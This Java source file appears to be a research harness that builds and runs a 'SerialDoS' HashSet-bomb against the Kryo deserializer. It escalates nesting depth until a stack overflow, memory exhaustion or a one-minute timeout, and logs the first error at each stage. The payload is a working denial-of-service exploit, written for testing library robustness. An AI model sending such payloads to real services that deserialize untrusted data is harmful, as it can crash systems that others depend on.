package io.github.ssc_fort.pov.kryo;

import com.esotericsoftware.kryo.Kryo;
import com.esotericsoftware.kryo.io.Input;
import com.esotericsoftware.kryo.io.Output;

import java.util.HashSet;
import java.util.Set;

/**
 * Standalone runner for the SerialDoS HashSet-bomb PoV (Kryo). It escalates the nesting depth from the
 * smallest generated input, consuming (deserializing) each, until one of three failure conditions
 * ends the run: (1) a StackOverflowError, (2) an OutOfMemoryError -- NOT caught, they crash the JVM;
 * or (3) the {@link #TIMEOUT_MILLIS} deadline -- a watchdog prints "timeout reached" and stops.
 *
 * The payload is built iteratively and serialized on a large-stack writer thread, so the WRITE
 * succeeds and the blow-up is on the READ side (the realistic vector: an attacker supplies bytes).
 * Ordinary exceptions from a single depth are swallowed so escalation continues; SOF/OOM are Errors,
 * so the catch (Exception) never catches them.
 *
 * Run: mvn -q compile exec:java
 */
public final class Main {
    public static final long TIMEOUT_MILLIS = 60_000; // one minute

    private Main() {}

    static volatile int curLevel = 0;
    static volatile String errType = null;     // FQN of the FIRST caught exception
    static volatile int errLevel = 0;          // level at which it was first seen
    static volatile String errPhase = null;    // "generation" or "consumption"
    static volatile String errStack = null;    // bounded stacktrace of the first caught exception
    static volatile boolean anySuccess = false;

    // A stacktrace bounded to 30 frames (+ cause head). A deep-recursion exception can carry tens of
    // thousands of frames; printing it whole floods the log and gets shredded by run-all-povs' tail
    // cap. Bounding guarantees the trace is small enough to always survive.
    static String boundedStack(Throwable t) {
        StringBuilder sb = new StringBuilder(String.valueOf(t));
        StackTraceElement[] st = t.getStackTrace();
        int lim = Math.min(st.length, 30);
        for (int i = 0; i < lim; i++) sb.append("\n\tat ").append(st[i]);
        if (st.length > lim) sb.append("\n\t... ").append(st.length - lim).append(" more frame(s)");
        Throwable c = t.getCause();
        if (c != null) sb.append("\nCaused by: ").append(c);
        return sb.toString();
    }

    // Remember the FIRST caught exception so reportEndState() can always re-emit it.
    static void recordError(String phase, int level, Throwable e) {
        if (errType == null) { errType = e.getClass().getName(); errLevel = level; errPhase = phase; errStack = boundedStack(e); }
    }

    // Re-emitted at the very end (by the watchdog) so it ALWAYS survives run-all-povs's tail cap: the
    // reached level, the first exception's bounded stacktrace, and a classifier line. Whenever ANY
    // exception occurred it is reported here -- as `other error:` if no level ever consumed cleanly
    // (=> other-error verdict), else as `note:` (verdict stays timeout/crash, but the exception that
    // ended escalation is still visible and drives review).
    static void reportEndState() {
        System.out.println("reached level " + curLevel);
        if (errType != null) {
            System.out.println("--- other exception stacktrace started here --- ");
            System.out.println("at input level " + errLevel + " (" + errPhase + ")");
            System.out.println(errStack);
            System.out.println("--- other exception stacktrace ends here --- ");
            if (!anySuccess)
                System.out.println("other error: " + errType + " (first seen at level " + errLevel + ", " + errPhase + ")");
            else
                System.out.println("note: " + errType + " first seen at level " + errLevel + " (" + errPhase + "); earlier level(s) consumed cleanly");
        }
        System.out.flush();
    }

    public static void main(String[] args) {
        // allocation-free hard kill: fires at TIMEOUT+3s even if the watchdog's own println cannot
        // allocate under a heap/GC explosion or a blocked stdout pipe.
        Thread killer = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS + 3_000L); } catch (InterruptedException e) { return; }
            Runtime.getRuntime().halt(3);
        }, "killer");
        killer.setDaemon(true); killer.start();

        Thread watchdog = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS); } catch (InterruptedException e) { return; }
            System.out.println("timeout reached"); reportEndState();
            System.out.flush();
            Runtime.getRuntime().halt(3);
        }, "timeout");
        watchdog.setDaemon(true); watchdog.start();

        // an uncaught SOF/OOM (an Error, not an Exception -> not caught below) crashes the JVM; print
        // its FQN (+ bounded stack) reliably at crash time so it survives run-all-povs' tail.
        Thread.setDefaultUncaughtExceptionHandler((thr, t) -> {
            System.out.println("terminal exception: " + t.getClass().getName());
            System.out.println(boundedStack(t));
            System.out.flush();
        });

        java.util.Set<String> reportedExceptions = new java.util.HashSet<>();
        for (int depth = 1; ; depth++) {
            curLevel = depth;
            System.out.printf("input at level %,d started%n", depth); System.out.flush();
            String phase = "generation";
            try {
                long beforeGeneration = System.nanoTime();
                byte[] input = generate(depth);
                long afterGeneration = System.nanoTime();
                phase = "consumption";
                consume(input);
                anySuccess = true;
                long afterConsumption = System.nanoTime();
                System.out.printf("input at level %,d is %,d bytes, generated in %,dms and consumed in %,dms%n",
                        depth, input.length,
                        (afterGeneration - beforeGeneration) / 1000,
                        (afterConsumption - afterGeneration) / 1000);
            } catch (Exception e) {
                // benign per-depth exception in generation OR consumption: capture the first one and
                // print a BOUNDED stacktrace once per distinct type (marker-wrapped, tagged w/ level).
                recordError(phase, depth, e);
                if (reportedExceptions.add(e.getClass().getName())) {
                    System.out.println("--- other exception stacktrace started here --- ");
                    System.out.println("at input level " + depth + " (" + phase + ")");
                    System.out.println(boundedStack(e));
                    System.out.println("--- other exception stacktrace ends here --- ");
                    System.out.flush();
                }
            }
        }
    }

    /** Nesting levels added per escalation step. */
    static final int NEST_STEP = 500;

    // generate some potentially vulnerable input at a given depth level: SerialDoS HashSet bomb
    static byte[] generate(int depth) {
        return serializeDeep(buildBomb(Math.max(1, depth)));
    }

    // consumes some generated input: deserialize with Kryo (reconstructs the HashSet graph -> recursive hashCode)
    static void consume(byte[] input) throws Exception {
        Kryo kryo = newKryo();
        try (Input in = new Input(input)) {
            kryo.readClassAndObject(in);
        }
    }

    static Kryo newKryo() {
        Kryo kryo = new Kryo();
        kryo.setRegistrationRequired(false);
        kryo.setReferences(true);
        return kryo;
    }

    /** Serialize on a writer thread with a 1 GB stack, so a deep WRITE does not overflow. */
    static byte[] serializeDeep(Object graph) {
        final byte[][] out = new byte[1][];
        final Throwable[] err = new Throwable[1];
        Thread t = new Thread(null, () -> {
            try {
                Kryo kryo = newKryo();
                try (Output o = new Output(1 << 16, -1)) {
                    kryo.writeClassAndObject(o, graph);
                    o.flush();
                    out[0] = o.toBytes();
                }
            } catch (Throwable e) { err[0] = e; }
        }, "kryo-writer", 1L << 30);
        t.start();
        try { t.join(); } catch (InterruptedException e) { Thread.currentThread().interrupt(); }
        if (err[0] instanceof RuntimeException) throw (RuntimeException) err[0];
        if (err[0] != null) throw new RuntimeException(err[0]);
        return out[0];
    }

    /** The paper's SerialDoS bomb (Listing 1.1): every child referenced by two parents. */
    static Set<Object> buildBomb(int depth) {
        Set<Object> root = new HashSet<>();
        Set<Object> s1 = root, s2 = new HashSet<>();
        for (int i = 0; i < depth; i++) {
            Set<Object> c1 = new HashSet<>(), c2 = new HashSet<>();
            c1.add("foo");
            s1.add(c1); s1.add(c2); s2.add(c1); s2.add(c2);
            s1 = c1; s2 = c2;
        }
        return root;
    }
}
